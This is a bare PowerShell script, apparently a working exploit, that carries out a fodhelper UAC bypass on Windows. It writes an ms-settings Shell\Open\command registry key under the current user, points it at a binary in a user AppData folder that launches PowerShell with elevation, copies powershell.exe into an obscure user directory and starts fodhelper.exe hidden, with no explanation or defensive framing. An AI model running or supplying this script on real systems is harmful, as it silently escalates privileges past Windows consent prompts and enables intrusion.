

New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\Users\Rafael\AppData\Local\Browser\cmd\bin /c powershell.exe -Command \"Start-Process powershell.exe -Verb RunAs\"" -Force
copy C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe "C:\Users\Rafael\kvtzye\test"
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden
